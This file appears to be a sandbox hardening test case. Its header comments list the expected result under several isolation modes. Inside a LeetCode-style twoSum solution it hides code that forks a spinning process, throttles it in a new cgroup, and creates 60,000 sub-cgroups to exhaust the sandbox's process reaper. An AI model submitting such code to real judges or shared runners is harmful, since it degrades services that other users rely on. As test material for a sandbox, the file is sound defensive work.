#: attack = "Throttles a spinner in a cgroup of its scope to a thousandth of a core, then makes 60,000 more: the server once looked for its killed processes in every one of them"
#: cpu_ms = 5000
#: wall_ms = 8000
#: full = "accepted"
#: bwrap = "accepted"
#: cgroup = "runtime_error"
#: rlimits = "accepted"
#: container = "accepted"

import os


def scope():
    """The run's scope, seen only from the cgroup keeper's `run` leaf without bubblewrap."""
    try:
        with open("/proc/self/cgroup") as f:
            group = f.read().strip().rsplit("::", 1)[1]
    except (OSError, IndexError):
        return None
    if not group.endswith("/run"):
        return None
    return "/sys/fs/cgroup" + group[: -len("/run")]


def write(path, value):
    with open(path, "w") as f:
        f.write(value)


class Solution:
    def twoSum(self, nums, target):
        found = scope()
        if found:
            hog = found + "/hog"
            os.mkdir(hog)
            pid = os.fork()
            if pid == 0:
                while True:
                    pass
            write(hog + "/cgroup.procs", str(pid))
            write(hog + "/cpu.max", "1000 1000000")
            for i in range(60000):
                os.mkdir(f"{hog}/{i}")
        return [0, 3]
